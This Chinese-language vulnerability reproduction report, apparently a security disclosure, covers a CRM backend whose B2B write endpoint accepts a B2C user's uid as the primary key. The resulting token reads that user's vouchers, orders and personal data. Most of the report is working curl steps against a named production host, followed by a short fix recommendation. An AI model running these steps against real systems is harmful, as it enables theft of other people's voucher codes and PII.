# B2B 写面接受 B2C uid 作为主键 → 身份域混淆读取他人券包

## 前置条件

- 一个真实存在的 B2C 用户 uid（从主站公开面/自建账号取得；先用自己账号验证）。
- 可访问 CRM 后端 `prod-platform-kstore-crm.kstore.global`；请求头 `storeId: <store-slug>`（前端公开值，不是凭据）、`Source: website`。
- **必须直连**：`curl -sk --noproxy '*'` 或 `python http.client(trust_env=False)`；本机 mitm 代理会改写响应。

## 复现步骤

### 1) 取基线

```bash
H='https://prod-platform-kstore-crm.kstore.global'
SID='kstore-global'
curl -sk --noproxy '*' -H "storeId: $SID" -H 'Source: website' \
  -o /dev/null -w '%{http_code} %{size_download}\n' "$H/v1/zz-<random>"
# 期望 401 / 103B {"error":"unauthenticated","errCode":"UNAUTHORIZED"}，作为"全局门在位"的锚点
```

### 2) B2B 写面创建主体，主键填目标 B2C uid

```bash
curl -sk --noproxy '*' -X PUT "$H/v1/users/b2b" \
  -H "storeId: $SID" -H 'Source: website' -H 'Content-Type: application/json' \
  -d '{"userID":"<目标B2C uid>","email":"<自己的测试邮箱>","role":"<低权角色>"}' \
  -D - -o create.txt
```

判据：200/201，且响应或后续查询中该 B2B 主体的 userID 与 B2C uid 完全一致（未被重写、未加前缀）。

### 3) 登录/刷新，检查 JWT claim

```bash
curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/login" \
  -H "storeId: $SID" -H 'Content-Type: application/json' \
  -d '{"email":"<自己的测试邮箱>","password":"<自设口令>"}' -o login.json
# 解 JWT payload：userID 必须等于 <目标B2C uid>，role/dpId 与创建时一致
```

### 4) 读取券包/订单（核心判据）

```bash
curl -sk --noproxy '*' "$H/v1/vouchers/my" -H "Authorization: Bearer <token>" -H "storeId: $SID"
```

判据：200 且返回券码明文（code）、面值、剩余余额；同时可读订单与 PII。
负控：换一个不存在的 uid 创建主体 → 券包应为空/报错，证明读到的是该 uid 名下资产而非公共数据。

## 常见失败原因

1. 少了 `storeId` 头 → 401/103，误判"接口不可达"。
2. 走了 stage 而不是 prod（或反之）→ 数据为空；先确认主机与库。
3. 主键字段名写错（userID / userId / id）→ 创建出的主体 userID 为空或自增，JWT claim 对不上。
4. 把"能创建主体"当结论——必须走到 JWT claim 相等 + 券包非空两步。

## 影响边界

坐实：B2B/B2C 主键空间未隔离 + JWT userID 直接取自主键 → 跨身份域读取他人券包/订单/PII。修复需在写面强制主键命名空间（如 `b2b:` 前缀）并在 JWT 签发时校验主体类型。